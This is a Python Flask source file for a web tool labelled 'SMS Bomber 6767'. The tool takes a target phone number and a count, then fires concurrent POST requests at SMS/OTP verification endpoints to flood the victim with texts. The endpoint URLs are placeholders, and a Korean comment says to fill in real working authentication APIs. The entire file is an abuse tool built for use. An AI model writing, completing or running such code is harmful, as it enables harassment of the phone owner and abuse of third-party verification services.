from flask import Flask, request, jsonify, render_template_string
import asyncio
import aiohttp
import random
import os

app = Flask(__name__)

HTML = """
<!DOCTYPE html>
<html lang="ko">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>SMS Bomber</title>
<style>
    body { background-color: #111; color: #fff; font-family: system-ui, sans-serif; margin: 0; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
    .container { width: 100%; max-width: 440px; padding: 20px; box-sizing: border-box; }
    h1 { font-size: 24px; text-align: center; margin-bottom: 20px; color: #ff2d2d; }
    .input-group { margin-bottom: 15px; }
    label { display: block; margin-bottom: 5px; font-size: 14px; color: #aaa; }
    input { width: 100%; padding: 12px; background-color: #222; border: 1px solid #333; border-radius: 6px; color: #fff; font-size: 16px; box-sizing: border-box; outline: none; }
    input:focus { border-color: #ff2d2d; }
    .btn { width: 100%; padding: 14px; background-color: #ff2d2d; color: #fff; border: none; border-radius: 6px; font-size: 16px; font-weight: bold; cursor: pointer; transition: 0.3s; }
    .btn:hover { background-color: #e60000; box-shadow: 0 0 15px rgba(255, 45, 45, 0.6); }
    .btn:active { background-color: #cc0000; }
    .btn:disabled { background-color: #555; cursor: not-allowed; }
    .terminal { margin-top: 20px; background-color: #000; border: 1px solid #333; border-radius: 6px; padding: 10px; height: 200px; overflow-y: auto; font-family: monospace; font-size: 12px; color: #0f0; white-space: pre-wrap; }
</style>
</head>
<body>
    <div class="container">
        <h1>SMS Bomber 6767</h1>
        <div class="input-group"><label>Target Phone (01012345678)</label><input type="text" id="phone" placeholder="01012345678"></div>
        <div class="input-group"><label>Request Count</label><input type="number" id="count" value="30"></div>
        <button class="btn" id="execBtn">Execute</button>
        <div class="terminal" id="log">Ready...</div>
    </div>
    <script>
        const btn = document.getElementById('execBtn');
        const logBox = document.getElementById('log');
        btn.addEventListener('click', async () => {
            const phone = document.getElementById('phone').value;
            const count = document.getElementById('count').value;
            if (!phone) { appendLog("[-] Error: Phone required."); return; }
            appendLog(`[+] Starting bomb on ${phone}...`);
            btn.disabled = true; btn.innerText = "Bombing...";
            try {
                const res = await fetch('/bomb', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ phone, count }) });
                const data = await res.json();
                if (res.ok) { appendLog(data.log); } else { appendLog(`[-] Server Error: ${data.error}`); }
            } catch (err) { appendLog(`[-] Network Error: ${err.message}`); }
            finally { btn.disabled = false; btn.innerText = "Execute"; }
        });
        function appendLog(text) { logBox.innerText += "\\n" + text; logBox.scrollTop = logBox.scrollHeight; }
    </script>
</body>
</html>
"""

# 여기에 실제 작동하는 인증 API 엔드포인트들을 채워 넣으면 됨
ENDPOINTS = [
    {"name": "Svc_A", "url": "https://api.example.com/auth/sms", "payload": lambda p: {"phone": p}},
    {"name": "Svc_B", "url": "https://api.example.org/otp", "payload": lambda p: {"tel": p}},
    {"name": "Svc_C", "url": "https://api.example.net/send", "payload": lambda p: {"msisdn": p}},
]

async def run_bomb(phone, count):
    logs = []
    sem = asyncio.Semaphore(10)
    
    async def send_one(session, i, ep):
        async with sem:
            try:
                async with session.post(ep["url"], json=ep["payload"](phone), timeout=5) as r:
                    if r.status in (200, 201, 202):
                        logs.append(f"[+] {i+1}/{count} [{ep['name']}] OK")
                    else:
                        logs.append(f"[-] {i+1} [{ep['name']}] Failed: {r.status}")
            except Exception as e:
                logs.append(f"[!] {i+1} [{ep['name']}] Error: {type(e).__name__}")
            await asyncio.sleep(random.uniform(0.1, 0.3))

    async with aiohttp.ClientSession() as session:
        tasks = []
        for i in range(int(count)):
            ep = random.choice(ENDPOINTS)
            tasks.append(send_one(session, i, ep))
        await asyncio.gather(*tasks)
    
    return "\n".join(logs)

@app.route('/')
def index():
    return render_template_string(HTML)

@app.route('/bomb', methods=['POST'])
def bomb():
    data = request.json
    try:
        log_output = asyncio.run(run_bomb(data.get('phone'), data.get('count', 10)))
        return jsonify({"log": log_output})
    except Exception as e:
        return jsonify({"error": str(e)}), 500

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
